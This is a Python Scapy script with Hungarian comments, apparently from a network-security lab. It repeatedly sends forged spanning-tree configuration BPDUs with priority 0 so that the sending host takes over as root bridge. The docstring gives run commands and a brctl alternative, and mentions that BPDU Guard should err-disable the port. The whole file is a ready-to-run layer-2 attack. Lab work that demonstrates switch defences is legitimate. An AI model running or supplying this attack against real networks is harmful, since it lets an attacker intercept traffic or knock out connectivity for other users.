#!/usr/bin/env python3
r"""0 prioritású BPDU-k küldése — a támadó igyekszik root bridge-gé válni.
A BPDU Guard emiatt err-disabled állapotba teszi a portot.

Futtatás (Linux/macOS): sudo python stp_takeover.py eth0
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\stp_takeover.py "Ethernet"

Alternatíva (csak Linux, megbízhatóbb): sudo brctl addbr br0 &&
  sudo brctl setbridgeprio br0 0 && sudo ip link set br0 up
"""
import sys, time
from scapy.all import Ether, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

LLC = b"\x42\x42\x03"   # 802.2 LLC: DSAP/SSAP=STP, control=UI


def stp_config_bpdu(root_id, bridge_id):
    """IEEE 802.1D Config BPDU — 35 bájt: 5 fejléc + 8 + 4 + 8 + 2 + 8."""
    header = b"\x00\x00"       # protocol identifier
    header += b"\x00"          # protocol version
    header += b"\x00"          # BPDU type = config
    header += b"\x00"          # flags
    path_cost = b"\x00\x00\x00\x00"  # 4 bájt (nem 2!)
    timers = b"\x14\x00\x14\x00\x04\x00\x0a\x00"
    bpdu = header + root_id + path_cost + bridge_id + b"\x80\x01" + timers
    assert len(bpdu) == 35
    return bpdu


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    att_mac = mac_of(iface)
    bid = b"\x00\x00" + bytes.fromhex(att_mac.replace(":", ""))
    frame = Ether(dst="01:80:c2:00:00:00", src=att_mac) / (LLC + stp_config_bpdu(bid, bid))
    print("[*] Rogue superior BPDU-k küldése (priority 0)... Ctrl+C a leállításhoz.")
    try:
        while True:
            sendp(frame, verbose=0, iface=iface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("[!] Leállítva. Nézd: 'show spanning-tree root' + syslog.")


if __name__ == "__main__":
    main()
